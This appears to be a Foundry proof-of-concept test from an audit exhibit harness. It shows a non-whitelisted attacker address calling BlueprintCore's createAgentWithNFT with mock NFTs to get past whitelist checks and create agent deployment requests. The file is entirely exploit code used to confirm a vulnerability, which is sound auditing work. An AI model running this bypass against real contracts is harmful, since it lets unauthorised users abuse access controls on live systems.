// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../../src/BlueprintCore.sol";

contract Exploit_576_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE0);
        _attacker(attacker);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId1 = 1;
        uint256 tokenId2 = 2;
        nft.mint(attacker, tokenId1);
        nft.mint(attacker, tokenId2);

        bytes32 projectId1 = keccak256("attacker-project-1");
        bytes32 projectId2 = keccak256("attacker-project-2");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (projectId1, proposal, address(0), serverURL, tokenId1)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        // Direct call confirms the forbidden effect persists even if _bypass snapshots state.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId2, proposal, address(0), serverURL, tokenId2);

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}

